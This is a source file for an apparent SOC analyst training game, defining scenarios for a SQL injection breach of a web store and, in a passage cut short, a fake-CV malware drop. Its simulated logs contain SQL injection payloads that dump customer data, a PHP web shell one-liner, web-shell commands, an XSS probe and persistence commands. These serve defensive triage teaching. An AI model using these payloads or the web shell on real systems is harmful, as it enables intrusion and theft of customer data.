// Two more built-in scenarios. Same format as custom scenarios (see docs/CREATING_SCENARIOS.md).
const ALL = ['easy', 'medium', 'hard']
const MED_UP = ['medium', 'hard']
const HARD = ['hard']

// ===========================================================================
// SQL injection against the web store (Souk Online LLC)
// ===========================================================================
const SQ_ATK = '203.0.113.55' // documentation range, not a real address

function sqliLogs() {
  const L = []
  const add = (t, host, source, msg) => L.push({ t, host, source, msg })
  const web = (t, ip, req, code, size, ua = 'Mozilla/5.0') => add(t, 'web-02', 'access.log', `${ip} - - "${req}" ${code} ${size} "${ua}"`)

  // normal traffic before and during the shift
  ;[-900, -540, -300, -120].forEach((t, i) => web(t, `198.51.100.${10 + i}`, 'GET /product.php?id=' + (20 + i) + ' HTTP/1.1', 200, 9000 + i * 311))
  web(3, '198.51.100.12', 'GET /category/shoes HTTP/1.1', 200, 14021)
  web(14, '198.51.100.12', 'GET /product.php?id=33 HTTP/1.1', 200, 9877)
  web(30, '198.51.100.19', 'GET /cart HTTP/1.1', 200, 4410)

  // a1: customer search with an apostrophe, blocked, then retried without it
  add(5, 'waf-01', 'modsec', 'ModSecurity: Access denied with code 403. [id "942100"] [msg "SQL Injection Attack Detected via libinjection"] [data "Matched Data: s&1c found within ARGS:q: women\'s shoes"] [uri "/search"] [client 198.51.100.31]')
  web(5, '198.51.100.31', "GET /search?q=women's+shoes HTTP/1.1", 403, 199)
  web(8, '198.51.100.31', 'GET /search?q=womens+shoes HTTP/1.1', 200, 18421)
  web(12, '198.51.100.31', 'GET /product.php?id=48 HTTP/1.1', 200, 10233)
  web(19, '198.51.100.31', 'POST /cart/add HTTP/1.1', 200, 311)

  // a2: internal scanner, scheduled
  for (let i = 0; i < 40; i += 1) web(14 + i * 0.5, '10.30.5.20', `GET /${['admin', 'backup', 'phpinfo.php', 'test', '.git/config', 'old', 'config.php.bak', 'server-status'][i % 8]}${i} HTTP/1.1`, 404, 196, 'Nessus SOAP')
  add(13, 'web-02', 'access.log', 'scan-01 started authenticated web scan of web-02 (schedule: weekly Tuesday 14:00-15:00, owner: security team)')

  // a5: crawler
  for (let i = 0; i < 12; i += 1) web(66 + i * 0.8, '192.0.2.88', `GET /old-category-${i} HTTP/1.1`, 404, 196, 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)')
  add(70, 'web-02', 'dns', 'reverse lookup 192.0.2.88 -> crawl-192-0-2-88.googlebot.com (forward lookup matches)')

  // a3 / a4: attacker probes, then extracts
  web(34, SQ_ATK, "GET /product.php?id=1' HTTP/1.1", 500, 1204, 'sqlmap/1.7')
  add(34, 'web-02', 'php-error', "PHP Fatal error: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version near ''' at line 1 in /var/www/shop/product.php:41")
  web(36, SQ_ATK, "GET /product.php?id=1'+AND+'1'='1 HTTP/1.1", 200, 9877, 'sqlmap/1.7')
  web(37, SQ_ATK, "GET /product.php?id=1'+AND+'1'='2 HTTP/1.1", 200, 2013, 'sqlmap/1.7')
  web(38, SQ_ATK, "GET /product.php?id=1'+ORDER+BY+9-- HTTP/1.1", 500, 1204, 'sqlmap/1.7')
  const payloads = ['1+UNION+SELECT+1,2,3,4,5,6,7,8--', '1+UNION+SELECT+null,@@version,user(),4,5,6,7,8--', '1+UNION+SELECT+null,table_name,null,4,5,6,7,8+FROM+information_schema.tables--', '1+UNION+SELECT+null,column_name,null,4,5,6,7,8+FROM+information_schema.columns+WHERE+table_name=0x637573746f6d657273--']
  payloads.forEach((p, i) => {
    web(48 + i * 3, SQ_ATK, `GET /product.php?id=${p} HTTP/1.1`, i === 0 ? 403 : 200, i === 0 ? 199 : 3400 + i * 900, 'sqlmap/1.7')
    add(48 + i * 3, 'waf-01', 'modsec', `ModSecurity: ${i === 0 ? 'Access denied with code 403' : 'Warning, anomaly score below threshold (allowed)'}. [id "942190"] [msg "Detects MSSQL code execution and information gathering attempts"] [uri "/product.php"] [client ${SQ_ATK}]`)
  })
  for (let i = 0; i < 12; i += 1) {
    web(56 + i * 0.6, SQ_ATK, `GET /product.php?id=${i}+AND+SLEEP(${i % 3}) HTTP/1.1`, i % 2 ? 403 : 200, i % 2 ? 199 : 9877, 'sqlmap/1.7')
  }

  // a10 vs a6: two large reads from the database
  add(90, 'db-01', 'mysql-audit', 'user=reporting host=10.30.6.12 db=shop query="SELECT o.id,o.total,c.email FROM orders o JOIN customers c ON c.id=o.customer_id WHERE o.month=\'2026-11\'" rows_returned=52310')
  add(89, 'bi-01', 'scheduler', 'Month-end report job started (CHG-2207, owner: finance analytics, window 14:30-15:00)')
  add(112, 'web-02', 'access.log', `${SQ_ATK} - - "GET /product.php?id=1+UNION+SELECT+id,email,password_hash,card_last4,5,6,7,8+FROM+customers+LIMIT+0,50000-- HTTP/1.1" 200 4810233 "sqlmap/1.7"`)
  add(113, 'db-01', 'mysql-audit', 'user=shop_app host=10.30.2.10 db=shop query="SELECT id,email,password_hash,card_last4,5,6,7,8 FROM customers LIMIT 0,50000" rows_returned=48112')
  add(60, 'db-01', 'mysql-audit', 'user=shop_app host=10.30.2.10 db=shop query="SELECT * FROM products WHERE id=1" rows_returned=1')
  add(-200, 'db-01', 'mysql-audit', 'user=shop_app host=10.30.2.10 db=shop query="SELECT * FROM products WHERE id=22" rows_returned=1')

  // a11: noisy scanner, blocked
  add(128, 'waf-01', 'modsec', 'ModSecurity: Access denied with code 403. [id "941100"] [msg "XSS Attack Detected via libinjection"] [uri "/search"] [client 198.51.100.77]')
  web(128, '198.51.100.77', 'GET /search?q=<script>alert(1)</script> HTTP/1.1', 403, 199, 'curl/8.1')

  // admin login, upload, webshell
  web(138, SQ_ATK, 'GET /admin/login HTTP/1.1', 200, 2210)
  web(141, SQ_ATK, 'POST /admin/login HTTP/1.1', 302, 0)
  add(141, 'web-02', 'app.log', `Admin login OK: user=shopadmin ip=${SQ_ATK} (usual source: 10.30.9.0/24)`)
  web(150, SQ_ATK, 'POST /admin/product-image-upload HTTP/1.1', 200, 88)
  add(153, 'web-02', 'syscheck', "ossec-syscheckd: File '/var/www/shop/uploads/c.php' added. size=61 md5=4f2d0c1b8a7e9d3c5b6a1f0e2d4c8b97 owner=www-data who-data=apache2")
  add(153, 'web-02', 'syscheck', "ossec-syscheckd: Content of '/var/www/shop/uploads/c.php': <?php if(isset($_GET['cmd'])){ system($_GET['cmd']); } ?>")

  // a9: deployment
  add(157, 'ci-03', 'deploy', 'Release 2.14 deploy started by deploy-bot (CHG-2209) to web-02')
  add(163, 'web-02', 'syscheck', "ossec-syscheckd: Integrity checksum changed for '/var/www/shop/index.php' who-data=deploy-bot process=rsync job=release-2.14")

  // a8
  web(188, SQ_ATK, 'GET /uploads/c.php?cmd=id HTTP/1.1', 200, 54)
  web(194, SQ_ATK, 'GET /uploads/c.php?cmd=cat+/var/www/shop/config.php HTTP/1.1', 200, 612)
  return L.sort((a, b) => a.t - b.t)
}

export const webSqli = {
  id: 'web-sqli',
  available: true,
  title: 'SQL injection against the web store',
  summary: 'Customers are shopping while a tool probes the store with SQL injection. Tell harmless blocked requests, scheduled scans and approved reports from the attack, and find out what the attacker took.',
  company: 'Souk Online LLC',
  startClock: '14:30:00',
  duration: 240,
  mitre: ['T1190 Exploit public-facing application', 'T1213 Data from information repositories', 'T1078 Valid accounts', 'T1505 Web shell'],
  hosts: [
    { name: 'web-02', ip: '10.30.2.10', os: 'Ubuntu 22.04', role: 'Online store (public)', criticality: 'Critical', note: 'Apache and PHP. Serves all customer traffic. The store queries db-01 as shop_app. Taking it offline stops all sales.' },
    { name: 'db-01', ip: '10.30.3.5', os: 'Ubuntu 22.04', role: 'MySQL database', criticality: 'Critical', note: 'Holds customers, orders and products. Accepts connections only from web-02 (shop_app) and bi-01 (reporting).' },
    { name: 'waf-01', ip: '10.30.1.2', os: 'Appliance', role: 'Web application firewall', criticality: 'High', note: 'Sits in front of web-02. Rule 942100 is known to block harmless searches that contain an apostrophe. In scoring mode: low-score attacks are logged but allowed.' },
    { name: 'bi-01', ip: '10.30.6.12', os: 'Windows Server 2022', role: 'Reporting server', criticality: 'Medium', note: 'Month-end finance reports run 14:30 to 15:00 as account "reporting". Approved under CHG-2207. Reads up to 100,000 rows.' },
    { name: 'scan-01', ip: '10.30.5.20', os: 'Ubuntu 22.04', role: 'Security team vulnerability scanner', criticality: 'Low', note: 'Weekly authenticated scan of web-02, Tuesdays 14:00 to 15:00. Generates many 404 errors.' },
    { name: 'ci-03', ip: '10.30.7.8', os: 'Ubuntu 22.04', role: 'Build server', criticality: 'High', note: 'Release 2.14 is deploying to web-02 today (CHG-2209, 14:30 to 15:30) as deploy-bot.' },
    { name: 'fw-edge', ip: '10.30.0.1', os: 'Firewall', role: 'Edge firewall', criticality: 'Critical', note: 'Block actions are applied here.' },
  ],
  accounts: [
    { name: 'shop_app', kind: 'Service account', note: 'Used by web-02 to query db-01. Normal queries return 1 to 50 rows. It should never read the whole customers table.' },
    { name: 'reporting', kind: 'Service account', note: 'Used by bi-01 for approved month-end reports. Large reads are normal 14:30 to 15:00.' },
    { name: 'deploy-bot', kind: 'Service account', note: 'Deploys releases from ci-03 using SSH keys.' },
    { name: 'shopadmin', kind: 'Store administrator', note: 'Merchandising team. Logs in to /admin from the office network, 10.30.9.0/24, during working hours.' },
    { name: 'www-data', kind: 'System', note: 'The web server process. It should not write PHP files to the uploads folder.' },
  ],
  intel: {
    [SQ_ATK]: { verdict: 'malicious', headline: 'Automated SQL injection scanner', details: ['Reported 2,140 times in the last 30 days', 'User agent seen: sqlmap', 'Hosting provider: ExampleCloud (Netherlands)', 'Not on any Souk Online allow-list'] },
    '198.51.100.31': { verdict: 'benign', headline: 'Residential internet connection', details: ['No reports', 'Normal browsing pattern: search, product pages, cart'] },
    '198.51.100.77': { verdict: 'suspicious', headline: 'Opportunistic scanner', details: ['Reported 9 times in the last 90 days', 'Category: web scanning', 'No link to any intrusion'] },
    '192.0.2.88': { verdict: 'benign', headline: 'Verified Googlebot', details: ['Reverse DNS: crawl-192-0-2-88.googlebot.com', 'Forward lookup matches', 'Search engine crawler'] },
    '10.30.5.20': { verdict: 'benign', headline: 'scan-01, security team scanner', details: ['Weekly scan, Tuesdays 14:00 to 15:00', 'Owner: security team'] },
    '10.30.6.12': { verdict: 'benign', headline: 'bi-01, reporting server', details: ['Month-end reports approved under CHG-2207'] },
    '10.30.2.10': { verdict: 'benign', headline: 'web-02, the production web server', details: ['Internal address', 'Hosts the store. Blocking it would stop all sales'] },
    reporting: { verdict: 'benign', headline: 'Reporting service account', details: ['Reads up to 100,000 rows during the month-end window', 'Change CHG-2207'] },
    shop_app: { verdict: 'suspicious', headline: 'Web application database account', details: ['Normal reads: 1 to 50 rows', 'No previous read above 200 rows'] },
    shopadmin: { verdict: 'suspicious', headline: 'Store administrator', details: ['Usual source: office network 10.30.9.0/24', 'Last normal login: yesterday 16:55 from the office'] },
    '/var/www/shop/uploads/c.php': { verdict: 'suspicious', headline: 'Unexpected PHP file in the uploads folder', details: ['The uploads folder should contain only images', 'No such file on the approved release'] },
    '4f2d0c1b8a7e9d3c5b6a1f0e2d4c8b97': { verdict: 'malicious', headline: 'PHP web shell (38 of 70 engines)', details: ['Runs any command passed in a request parameter'] },
    '/var/www/shop/index.php': { verdict: 'benign', headline: 'Store front page', details: ['Rewritten by every release', 'Release 2.14 is deploying today'] },
    'deploy-bot': { verdict: 'benign', headline: 'Deployment service account', details: ['Deploys releases from ci-03 using SSH keys', 'Release 2.14 under CHG-2209 today'] },
  },
  logs: sqliLogs(),
  alerts: [
    {
      id: 'q1', at: 6, rule: '31103', level: 7, levels: ALL, weight: 1,
      title: 'WAF: SQL injection attempt blocked',
      host: 'waf-01', agent: '002', srcIp: '198.51.100.31', user: null,
      summary: 'The web application firewall blocked a search request from 198.51.100.31 as SQL injection.',
      raw: 'ModSecurity: Access denied with code 403. [id "942100"] [msg "SQL Injection Attack Detected via libinjection"] [data "Matched Data: s&1c found within ARGS:q: women\'s shoes"] [uri "/search"] [client 198.51.100.31]',
      observables: [{ type: 'ip', value: '198.51.100.31' }],
      evidence: ['198.51.100.31'],
      keyTerms: ['apostrophe', "women's", 'search', 'false positive', 'customer', 'retry', 'benign'],
      hint: 'Read the matched data. What did the customer actually type? Then see what the same address did next in the Logs tab.',
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: "The customer searched for \"women's shoes\". The apostrophe tripped a known noisy firewall rule. The request was blocked, and the customer retried without it and carried on shopping. Nothing to do.",
      lesson: 'A firewall match is a claim, not a fact. Read the matched data and what the source did next.',
    },
    {
      id: 'q2', at: 18, rule: '31151', level: 8, levels: ALL, weight: 1,
      title: 'Web server: multiple 404 errors from the same source',
      host: 'web-02', agent: '001', srcIp: '10.30.5.20', user: null,
      summary: '10.30.5.20 produced about 40 requests for missing pages in 20 seconds.',
      raw: 'Rule 31151 fired (frequency 40 in 20s): multiple web server 400 error codes from same source. srcip=10.30.5.20 useragent="Nessus SOAP"',
      observables: [{ type: 'ip', value: '10.30.5.20' }],
      evidence: ['10.30.5.20'],
      keyTerms: ['scan-01', 'scanner', 'scheduled', 'security team', 'tuesday', 'nessus', 'internal'],
      hint: 'Who is 10.30.5.20? Check Assets and the day of the week.',
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'scan-01 is the security team’s weekly vulnerability scanner, and today is Tuesday, inside its 14:00 to 15:00 window. The "Nessus SOAP" user agent matches.',
      lesson: 'Blocking your own scanner is a self-inflicted outage. Check the asset notes first.',
    },
    {
      id: 'q3', at: 40, rule: '31171', level: 7, levels: ALL, weight: 1,
      title: 'Web server: SQL error returned to a client',
      host: 'web-02', agent: '001', srcIp: SQ_ATK, user: null,
      summary: 'A request returned HTTP 500 with a MySQL syntax error. The request came from 203.0.113.55.',
      raw: `Rule 31171 fired: HTTP 500 with database error in response. GET /product.php?id=1' srcip=${SQ_ATK} useragent="sqlmap/1.7" error="You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version"`,
      observables: [{ type: 'ip', value: SQ_ATK }],
      evidence: [SQ_ATK],
      keyTerms: [SQ_ATK, 'sqlmap', 'sql', 'injection', 'error', 'probe', 'apostrophe', 'quote'],
      hint: 'Look at the user agent, then look the address up.',
      truth: { verdict: 'tp', severity: 'medium', required: ['block-ip'], optional: ['escalate'] },
      explain: 'The user agent is sqlmap, an automated SQL injection tool. A stray quote made the page leak a database error, which confirms the page builds its query from user input. The attack has started.',
      lesson: 'A database error in a response is the attacker’s confirmation. It is the moment a probe becomes an exploit.',
    },
    {
      id: 'q4', at: 62, rule: '31106', level: 10, levels: ALL, weight: 1.5,
      title: 'WAF: multiple SQL injection attempts from one source',
      host: 'waf-01', agent: '002', srcIp: SQ_ATK, user: null,
      summary: '18 SQL injection requests from 203.0.113.55 in 40 seconds. 12 were blocked and 6 were allowed.',
      raw: `ModSecurity: 18 requests matching SQLi rules in 40s from ${SQ_ATK} uri=/product.php args=id. 12 denied, 6 allowed (anomaly score below threshold). Sample: id=1 UNION SELECT null,@@version,user(),4,5,6,7,8--`,
      observables: [{ type: 'ip', value: SQ_ATK }],
      evidence: [SQ_ATK],
      keyTerms: [SQ_ATK, 'union', 'select', 'allowed', 'sqlmap', 'blocked', 'extract', 'information_schema'],
      hint: 'The firewall blocked some of them. What about the other six?',
      truth: { verdict: 'tp', severity: 'high', required: ['block-ip', 'escalate'], optional: [] },
      explain: 'The firewall only logs low-score requests in this mode, so six UNION SELECT queries got through, including one that read the database version and another that listed table names. "Blocked" does not mean "safe".',
      lesson: 'Count what was allowed, not just what was blocked.',
    },
    {
      id: 'q5', at: 75, rule: '31151', level: 6, levels: MED_UP, weight: 1,
      title: 'Web server: multiple 404 errors from the same source',
      host: 'web-02', agent: '001', srcIp: '192.0.2.88', user: null,
      summary: '192.0.2.88 requested a dozen old category pages that no longer exist.',
      raw: 'Rule 31151 fired (frequency 12 in 10s): multiple web server 400 error codes from same source. srcip=192.0.2.88 useragent="Mozilla/5.0 (compatible; Googlebot/2.1)"',
      observables: [{ type: 'ip', value: '192.0.2.88' }],
      evidence: ['192.0.2.88'],
      keyTerms: ['googlebot', 'crawler', 'search engine', 'verified', 'reverse dns', '404', 'benign'],
      hint: null,
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'Real Googlebot: the reverse DNS name is on googlebot.com and the forward lookup matches. A user agent alone proves nothing, because anyone can claim to be Googlebot, but here the DNS check passes.',
      lesson: 'Verify a claimed crawler with reverse and forward DNS before you trust or block it.',
    },
    {
      id: 'q6', at: 92, rule: '84012', level: 5, levels: MED_UP, weight: 1,
      title: 'MySQL: large result set returned',
      host: 'db-01', agent: '003', srcIp: '10.30.6.12', user: 'reporting', ipLabel: 'Client IP',
      summary: 'The reporting account read 52,310 rows from the orders and customers tables.',
      raw: 'mysql-audit: user=reporting host=10.30.6.12 db=shop query="SELECT o.id,o.total,c.email FROM orders o JOIN customers c ON c.id=o.customer_id WHERE o.month=\'2026-11\'" rows_returned=52310',
      observables: [{ type: 'ip', value: '10.30.6.12' }, { type: 'user', value: 'reporting' }],
      evidence: ['reporting'],
      keyTerms: ['reporting', 'bi-01', 'chg-2207', 'month-end', 'approved', 'scheduled', 'finance'],
      hint: null,
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'The finance month-end report, approved under CHG-2207, run by the reporting account from bi-01 inside its window. A large read, but an expected one.',
      lesson: 'The same alert can be normal for one account and an emergency for another. Look at who and from where.',
    },
    {
      id: 'q7', at: 120, rule: '84012', level: 5, levels: ALL, weight: 3,
      title: 'MySQL: large result set returned',
      host: 'db-01', agent: '003', srcIp: '10.30.2.10', user: 'shop_app', ipLabel: 'Client IP',
      summary: 'The shop_app account read 48,112 rows from the customers table.',
      raw: 'mysql-audit: user=shop_app host=10.30.2.10 db=shop query="SELECT id,email,password_hash,card_last4,5,6,7,8 FROM customers LIMIT 0,50000" rows_returned=48112',
      observables: [{ type: 'ip', value: '10.30.2.10' }, { type: 'user', value: 'shop_app' }],
      evidence: ['shop_app', '10.30.2.10'],
      keyTerms: ['shop_app', 'customers', 'password_hash', 'exfil', 'data theft', 'union', 'sqlmap', SQ_ATK, 'web-02', 'injection'],
      hint: 'The title is identical to the previous report alert. Compare the account, the table and the columns. Then check the web server log around the same time.',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'reset-account'], optional: ['isolate-host'] },
      explain: 'The attacker used the injection to dump the customers table through the web application: emails, password hashes and card endings for 48,112 customers. The query came from web-02 itself, which is why the database saw only the shop_app account.',
      lesson: 'Wazuh rated this level 5, the same as the harmless report. Never block 10.30.2.10: it is your own web server. The real source is in the web log.',
    },
    {
      id: 'q8', at: 130, rule: '31105', level: 6, levels: HARD, weight: 1,
      title: 'WAF: cross-site scripting attempt blocked',
      host: 'waf-01', agent: '002', srcIp: '198.51.100.77', user: null,
      summary: 'The firewall blocked a script tag in a search request from 198.51.100.77.',
      raw: 'ModSecurity: Access denied with code 403. [id "941100"] [msg "XSS Attack Detected via libinjection"] [uri "/search"] [client 198.51.100.77]',
      observables: [{ type: 'ip', value: '198.51.100.77' }],
      evidence: ['198.51.100.77'],
      keyTerms: ['blocked', 'xss', 'scanner', 'opportunistic', 'no follow-up', '198.51.100.77', 'curl'],
      hint: null,
      truth: { verdict: 'fp', severity: null, required: [], optional: ['block-ip'] },
      explain: 'A single scripted XSS probe from a generic scanner. The firewall blocked it and there was no follow-up. Different address, different attack, unrelated to the SQL injection.',
      lesson: 'Do not link alerts only because they hit the same site at the same time.',
    },
    {
      id: 'q9', at: 142, rule: '31190', level: 4, levels: ALL, weight: 2,
      title: 'Web application: administrator login',
      host: 'web-02', agent: '001', srcIp: SQ_ATK, user: 'shopadmin',
      summary: 'shopadmin logged in to the store admin panel from 203.0.113.55.',
      raw: `Dec 15 14:32:21 web-02 app.log: Admin login OK: user=shopadmin ip=${SQ_ATK} (usual source: 10.30.9.0/24)`,
      observables: [{ type: 'ip', value: SQ_ATK }, { type: 'user', value: 'shopadmin' }],
      evidence: [SQ_ATK, 'shopadmin'],
      keyTerms: [SQ_ATK, 'shopadmin', 'admin', 'stolen', 'credentials', 'hash', 'cracked', 'same address'],
      hint: 'A normal admin login. Is it from the normal place?',
      truth: { verdict: 'tp', severity: 'high', required: ['block-ip', 'reset-account', 'escalate'], optional: [] },
      explain: 'The attacker dumped the users table, including the administrator’s password hash, then cracked it and logged in from the same address that ran the injection. Valid credentials make this look routine.',
      lesson: 'Check where a login comes from, not just whether it succeeded.',
    },
    {
      id: 'q10', at: 156, rule: '554', level: 7, levels: ALL, weight: 2,
      title: 'File added to the system',
      host: 'web-02', agent: '001', srcIp: null, user: 'www-data',
      summary: '/var/www/shop/uploads/c.php was created by the web server process.',
      raw: "ossec-syscheckd: File '/var/www/shop/uploads/c.php' added. size=61 md5=4f2d0c1b8a7e9d3c5b6a1f0e2d4c8b97 owner=www-data who-data=apache2 content: <?php if(isset($_GET['cmd'])){ system($_GET['cmd']); } ?>",
      observables: [
        { type: 'file', value: '/var/www/shop/uploads/c.php' },
        { type: 'hash', value: '4f2d0c1b8a7e9d3c5b6a1f0e2d4c8b97' },
      ],
      evidence: ['4f2d0c1b8a7e9d3c5b6a1f0e2d4c8b97'],
      keyTerms: ['webshell', 'web shell', 'php', 'uploads', 'cmd', 'system', 'upload', 'image'],
      hint: 'Read the file content in the raw log. What does that one line of PHP do?',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'isolate-host'], optional: ['block-ip'] },
      explain: 'A web shell: one line of PHP that runs any command passed in the URL. The attacker, logged in as admin, uploaded it disguised as a product image. Anyone who knows the address can now run commands on the server.',
      lesson: 'When code execution is planted on the server, resetting a password is not enough. The server has to be contained.',
    },
    {
      id: 'q11', at: 164, rule: '550', level: 7, levels: MED_UP, weight: 1,
      title: 'Integrity checksum changed',
      host: 'web-02', agent: '001', srcIp: '10.30.7.8', user: 'deploy-bot',
      summary: '/var/www/shop/index.php was modified by deploy-bot.',
      raw: "ossec-syscheckd: Integrity checksum changed for '/var/www/shop/index.php' who-data=deploy-bot process=rsync job=release-2.14",
      observables: [{ type: 'file', value: '/var/www/shop/index.php' }, { type: 'user', value: 'deploy-bot' }],
      evidence: ['/var/www/shop/index.php'],
      keyTerms: ['deploy-bot', 'release', 'chg-2209', 'ci-03', 'scheduled', 'expected', 'deployment'],
      hint: null,
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'Release 2.14, approved under CHG-2209, deployed by deploy-bot from ci-03. A file change on a compromised server looks alarming, but this one is the approved release, not the attacker’s.',
      lesson: 'Not every change on a compromised host is the attacker. Match each one to who and why.',
    },
    {
      id: 'q12', at: 190, rule: '31195', level: 12, levels: ALL, weight: 2,
      title: 'Web server: PHP file in uploads requested with a command',
      host: 'web-02', agent: '001', srcIp: SQ_ATK, user: null,
      summary: '203.0.113.55 requested /uploads/c.php?cmd=id and got a response.',
      raw: `${SQ_ATK} - - "GET /uploads/c.php?cmd=cat+/var/www/shop/config.php HTTP/1.1" 200 612`,
      observables: [{ type: 'ip', value: SQ_ATK }, { type: 'file', value: '/var/www/shop/uploads/c.php' }],
      evidence: [SQ_ATK],
      keyTerms: [SQ_ATK, 'webshell', 'web shell', 'c.php', 'cmd', 'config.php', 'command execution', 'isolate'],
      hint: 'Which file is being requested? Have you seen it earlier?',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'isolate-host', 'block-ip'], optional: [] },
      explain: 'The attacker is using the web shell: first id, then reading the application configuration, which contains the database password. They are running commands on the server now.',
      lesson: 'The chain is complete: probe, database error, data theft, admin takeover, web shell, commands. Each alert alone looked small.',
    },
  ],
}

// ===========================================================================
// Malicious file dropped on an HR workstation (Gulf Dental Group)
// ===========================================================================
const MW_C2 = '192.0.2.150'
const MW_LURE = '203.0.113.200'
const MW_EXE_MD5 = 'b7e1c5a09d3f4e2a8c6b1f0d93a47e55'
const MW_UPD_MD5 = 'c3a97d20e18b4f6d95a2c0e7f1b83d64'
const MW_EXE = 'C:\\Users\\m.salim\\Downloads\\CV_Fatima_Yusuf.pdf.exe'
const MW_UPD = 'C:\\Users\\m.salim\\AppData\\Roaming\\svc\\upd.exe'

function malwareLogs() {
  const L = []
  const add = (t, host, source, msg) => L.push({ t, host, source, msg })
  add(-1800, 'hr-ws-02', 'Sysmon', 'EventID 1 Process created: C:\\Program Files\\Microsoft Office\\OUTLOOK.EXE parent=explorer.exe user=m.salim')
  add(-900, 'hr-ws-02', 'Sysmon', 'EventID 3 Network connection: msedge.exe -> 13.107.42.14:443 (outlook.office.com) user=m.salim')
  add(-1200, 'hr-ws-04', 'Sysmon', 'EventID 3 Network connection: chrome.exe -> 198.51.100.40:443 (portal.payroll-provider.example) user=a.rashid')
  add(-600, 'it-ws-03', 'Sysmon', 'EventID 1 Process created: powershell.exe -File inventory.ps1 (signed, publisher: Gulf Dental IT) user=it.admin')
  add(-300, 'hr-ws-05', 'Sysmon', 'EventID 1 Process created: PatchAgentSvc.exe parent=services.exe user=SYSTEM')
  // m1
  add(6, 'hr-ws-02', 'syscheck', "ossec-syscheckd: File 'C:\\Users\\m.salim\\Downloads\\Q4-staff-rota.xlsx' added. size=48211 who-data=msedge.exe source=https://gdg.sharepoint.example/hr/Q4-staff-rota.xlsx")
  // the lure
  add(12, 'hr-ws-02', 'Outlook', 'Message opened: "Application for Receptionist role" from f.yusuf@mail-example.net, link to http://' + MW_LURE + '/CV_Fatima_Yusuf.pdf.exe')
  add(14, 'hr-ws-02', 'syscheck', `ossec-syscheckd: File '${MW_EXE}' added. size=412672 md5=${MW_EXE_MD5} who-data=msedge.exe source=http://${MW_LURE}/CV_Fatima_Yusuf.pdf.exe`)
  add(21, 'hr-ws-02', 'Sysmon', `EventID 1 Process created: ${MW_EXE} pid=4120 parent=explorer.exe user=m.salim`)
  add(23, 'hr-ws-02', 'Sysmon', 'EventID 1 Process created: C:\\Windows\\System32\\cmd.exe /c schtasks /create /tn "OneDriveSyncHelper" /tr "C:\\Users\\m.salim\\AppData\\Roaming\\svc\\upd.exe" /sc minute /mo 10 /f parent=CV_Fatima_Yusuf.pdf.exe pid=4188')
  add(23, 'hr-ws-02', 'Sysmon', 'EventID 1 Process created: C:\\Windows\\System32\\schtasks.exe /create /tn "OneDriveSyncHelper" /tr "...\\svc\\upd.exe" /sc minute /mo 10 /f parent=cmd.exe pid=4196')
  add(24, 'hr-ws-02', 'syscheck', `ossec-syscheckd: File '${MW_UPD}' added. size=88064 md5=${MW_UPD_MD5} who-data=CV_Fatima_Yusuf.pdf.exe`)
  add(26, 'hr-ws-02', 'Sysmon', `EventID 1 Process created: ${MW_UPD} pid=5012 parent=cmd.exe user=m.salim`)
  add(28, 'hr-ws-02', 'Defender', `Threat detected: Trojan:Win32/Dropper.A file=${MW_EXE} action=Remove status=Quarantined`)
  add(29, 'hr-ws-02', 'Defender', 'Remediation: file removed. Process pid 4120 exited. Child processes spawned before detection (pid 5012) were not scanned.')
  // m3 EICAR test
  add(45, 'sec-lab-01', 'Defender', 'Threat detected: Virus:DOS/EICAR_Test_File file=C:\\labtest\\eicar.com user=sec.tester action=Remove status=Quarantined')
  add(44, 'sec-lab-01', 'change', 'CHG-3310 approved: antivirus detection tests on sec-lab-01, 09:00 to 11:00, owner sec.tester')
  // beacons
  ;[41, 101, 161, 221].forEach((t) => add(t, 'hr-ws-02', 'Sysmon', `EventID 3 Network connection: ${MW_UPD} -> ${MW_C2}:443 user=m.salim`))
  // m5 patch agent task
  add(80, 'hr-ws-05', 'Sysmon', 'EventID 1 Process created: schtasks.exe /create /tn "ITPatchCheck" /tr "C:\\Program Files\\PatchAgent\\check.exe" /sc daily parent=PatchAgentSvc.exe user=SYSTEM')
  // m7 payroll
  add(115, 'hr-ws-04', 'Sysmon', 'EventID 3 Network connection: chrome.exe -> 198.51.100.40:443 (portal.payroll-provider.example) user=a.rashid')
  // m8 lsass
  add(125, 'hr-ws-02', 'Sysmon', `EventID 10 Process accessed: source=${MW_UPD} target=C:\\Windows\\System32\\lsass.exe granted_access=0x1010 user=m.salim`)
  // m9 powershell
  add(147, 'it-ws-03', 'Sysmon', 'EventID 1 Process created: powershell.exe -EncodedCommand JABpAG4AdgAgAD0AIABHAGUAdAAtAEMAbwBtAHAAdQB0AGUAcgBJAG4AZgBvAA== (signed script: inventory.ps1, publisher: Gulf Dental IT) user=it.admin')
  // m10 lateral
  add(170, 'fs-01', 'Security', 'EventID 4624: logon type 3 (network). Account: m.salim. Source: 10.40.6.22 (hr-ws-02)')
  add(171, 'fs-01', 'Security', 'EventID 5140: network share accessed \\\\fs-01\\C$ Account: m.salim. Source: 10.40.6.22')
  add(-3000, 'fs-01', 'Security', 'EventID 5140: network share accessed \\\\fs-01\\HR Account: m.salim. Source: 10.40.6.22')
  return L.sort((a, b) => a.t - b.t)
}

export const malwareDrop = {
  id: 'malware-drop',
  available: true,
  title: 'Malicious file dropped on an HR workstation',
  summary: 'Antivirus catches a fake CV and quarantines it automatically. Decide whether that was the end of it, and which other alerts belong to the same incident.',
  company: 'Gulf Dental Group',
  startClock: '09:12:00',
  duration: 240,
  mitre: ['T1566 Phishing', 'T1204 User execution', 'T1053 Scheduled task', 'T1003 OS credential dumping', 'T1021 Remote services'],
  hosts: [
    { name: 'hr-ws-02', ip: '10.40.6.22', os: 'Windows 11', role: 'HR workstation', criticality: 'Medium', note: 'Used by m.salim, an HR officer who receives CVs by email all day. Normally accesses only the HR share on fs-01.' },
    { name: 'hr-ws-04', ip: '10.40.6.24', os: 'Windows 11', role: 'HR workstation', criticality: 'Medium', note: 'Used by a.rashid for payroll. Connects to the payroll provider portal daily.' },
